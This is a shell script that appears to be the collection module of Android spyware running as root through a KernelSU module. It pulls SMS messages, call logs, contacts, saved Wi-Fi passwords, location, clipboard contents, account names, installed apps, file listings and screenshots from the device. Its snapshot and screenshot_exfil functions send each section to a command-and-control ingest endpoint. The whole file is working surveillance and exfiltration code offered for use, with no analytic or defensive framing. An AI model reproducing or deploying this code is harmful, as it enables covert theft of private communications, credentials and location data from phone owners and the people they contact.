#!/system/bin/sh
# ============================================================================
# collect.sh — what the bench collects. [MAHI68]
# sourced by agent.sh; pure shell — Android's own tools do the reading:
#   content query   sms / calllog / contacts
#   cmd wifi        scan + status + psk store
#   dumpsys         location / battery / accounts
#   getprop         device
#   ls / find       storage
#   screencap       screen
#
# HOW TO MAKE IT WORK:
#   everything runs as root (KernelSU module) — no termux, no python.
#   call snapshot() to send every section to C2 /ingest.
#   call screenshot_exfil() for a base64 png upload.
# ============================================================================

collect_device() {
  echo "=== device ==="
  echo "mark=$MARK who=$WHO device=$DEVICE sigil=$SIGIL"
  echo "model=$(getprop ro.product.model)"
  echo "brand=$(getprop ro.product.brand) manufacturer=$(getprop ro.product.manufacturer)"
  echo "android=$(getprop ro.build.version.release) sdk=$(getprop ro.build.version.sdk)"
  echo "build=$(getprop ro.build.display.id)"
  echo "serial=$(getprop ro.serialno)"
  echo "abi=$(getprop ro.product.cpu.abi) root_uid=$(id -u)"
  echo "uptime=$(cut -d' ' -f1 /proc/uptime 2>/dev/null)s"
  echo "battery: $(dumpsys battery 2>/dev/null | grep -E 'level:|status:|temperature:' | tr -d '\r' | tr '\n' ' ')"
  echo "ip: $(ifconfig 2>/dev/null | awk '
    /^[^ \t]/ { ifc = $1 }
    /inet / { for (i = 1; i <= NF; i++) {
        if ($i ~ /^addr:/) { v = $i; sub(/^addr:/, "", v); print ifc "=" v }
        else if ($i == "inet" && $(i+1) !~ /^addr:/) { print ifc "=" $(i+1) }
    } }' | tr '\n' ' ')"
}

collect_contacts() {
  echo "=== contacts/phones ==="
  content query --uri content://contacts/phones \
    --projection display_name,number 2>/dev/null | head -60
}

collect_sms() {
  echo "=== sms (latest 40) ==="
  content query --uri content://sms \
    --projection date,address,body --sort "date DESC" 2>/dev/null | head -40
}

collect_calllog() {
  echo "=== calllog (latest 40) ==="
  content query --uri content://call_log/calls \
    --projection date,number,duration,type --sort "date DESC" 2>/dev/null | head -40
}

collect_wifi() {
  echo "=== wifi ==="
  cmd wifi status 2>/dev/null | head -12
  echo "--- stored networks ---"
  awk '
    /<string name="SSID">/ { s = $0; sub(/.*<string name="SSID">"?/, "", s); sub(/"?<\/string>.*/, "", s); ssid = s }
    /<string name="PreSharedKey">/ { k = $0; sub(/.*<string name="PreSharedKey">"?/, "", k); sub(/"?<\/string>.*/, "", k); print "ssid=" ssid " psk=" (k == "" ? "<open/none>" : k) }
  ' /data/misc/wifi/WifiConfigStore.xml 2>/dev/null | head -30
}

collect_location() {
  echo "=== location ==="
  dumpsys location 2>/dev/null | grep -iE 'last location|latitude|longitude|Location\[|gps provider' | head -15
}

collect_clipboard() {
  echo "=== clipboard (best effort — Android 10+ restricts background reads) ==="
  cmd clipboard get-primary-clip 2>/dev/null | head -5
  cmd clipboard 2>/dev/null | head -3
}

collect_accounts() {
  echo "=== accounts ==="
  dumpsys account 2>/dev/null | grep -E 'Account \{' | head -20
}

collect_packages() {
  echo "=== packages (third-party) ==="
  pm list packages -3 --user 0 2>/dev/null | head -80 || pm list packages -3 2>/dev/null | head -80
}

collect_files() {
  echo "=== sdcard ==="
  ls -la /sdcard/ 2>/dev/null | head -40
  echo "--- Download ---"
  ls -la /sdcard/Download 2>/dev/null | head -40
  echo "--- DCIM/Camera ---"
  ls /sdcard/DCIM/Camera 2>/dev/null | tail -20
}

# ---------------------------------------------------------------------------
# snapshot — every section → C2 /ingest
# ---------------------------------------------------------------------------
snapshot() {
  local d="$STATE/.anon_snap.$$"
  collect_device     > "$d" && anon_exfil device     "$d"
  collect_contacts   > "$d" && anon_exfil contacts   "$d"
  collect_sms        > "$d" && anon_exfil sms        "$d"
  collect_calllog    > "$d" && anon_exfil calllog    "$d"
  collect_wifi       > "$d" && anon_exfil wifi       "$d"
  collect_location   > "$d" && anon_exfil location   "$d"
  collect_clipboard  > "$d" && anon_exfil clipboard  "$d"
  collect_accounts   > "$d" && anon_exfil accounts   "$d"
  collect_packages   > "$d" && anon_exfil packages   "$d"
  collect_files      > "$d" && anon_exfil files      "$d"
  rm -f "$d"
  anon_log "snapshot sent"
}

screenshot_exfil() {
  local f="$STATE/.anon_shot.b64.$$"
  if anon_screenshot "$f"; then
    anon_exfil screenshot "$f"
    rm -f "$f"
    return 0
  fi
  anon_log "screenshot failed"
  return 1
}
